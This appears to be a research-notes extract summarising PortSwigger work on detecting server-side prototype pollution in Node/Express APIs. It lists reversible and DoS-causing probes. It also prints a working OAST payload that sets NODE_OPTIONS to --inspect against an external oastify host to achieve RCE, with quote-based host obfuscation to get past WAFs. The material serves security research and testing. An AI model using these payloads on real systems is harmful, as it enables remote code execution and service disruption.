# Extract: Heyes - Server-side prototype pollution: Black-box detection without the DoS

- **Vuln type / sub-variant:** SSPP black-box detection methodology (the authoritative source for safe, non-destructive probes) + OAST RCE detection.
- **Target type:** Node/Express apps behind an API; no source access.
- **Recon signal:** A subtle, reversible change in server behavior after injecting a config property into `__proto__` of a merged JSON body.
- **Root cause:** Undefined framework config options (Express/qs/body-parser/http-errors/cors) are read off the polluted prototype.
- **Exploitation steps (detection probes):**
  1. DoS-causing (own targets only): `encoding` (crash), Object.keys override, `expect` (stuck 417), body/`_body` overwrite (stored XSS but permanent).
  2. Safe manual (may need reflection): parameter-limit, ignore-query-prefix, allow-dots, content-type UTF-7.
  3. Safe automated (Burp ext): `json spaces` (indentation), CORS `exposedHeaders` (reflected header), `status` (obscure code flip), OPTIONS `head` (HEAD omitted), JSON-reflection (`__proto__` vs `__proto__x`; Lodash excluded-property), immutable-prototype generic test (`({}).__proto__.__proto__={}` throws vs `="x"` no-op).
  4. OAST (async detect + exploit in one): `{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=id\"\".oastify\"\".com"}}` -> DNS hit + RCE via devtools; double-quotes obfuscate host past WAFs.
- **Bypasses used:** Host obfuscation with `""`; `_addHeaderLine` undefined-check abuse for the UTF-7 charset trick.
- **Impact:** Reliable, safe confirmation of SSPP; direct path to RCE via `--inspect`.
- **Bounty:** n/a (research; Burp extension released).
- **Lesson / pattern:** On a live target, NEVER use destructive probes - pick a reversible one (json-spaces / status / OAST). The OAST payload both detects and exploits, with no shell-command injection needed. Engine fingerprinting via reflected native-code property names.
- **Source:**
  - Title: Server-side prototype pollution: Black-box detection without the DoS
  - Author: Gareth Heyes (PortSwigger Research)
  - URL: https://portswigger.net/research/server-side-prototype-pollution
  - Date: 2023-02-15
  - Disclosed report: none (cites Kibana, Blitz.js, Arteau NSEC18, Shcherbakov silent-spring)
  - Raw file: `sources/prototype-pollution/05-portswigger-heyes-sspp-blackbox.md`
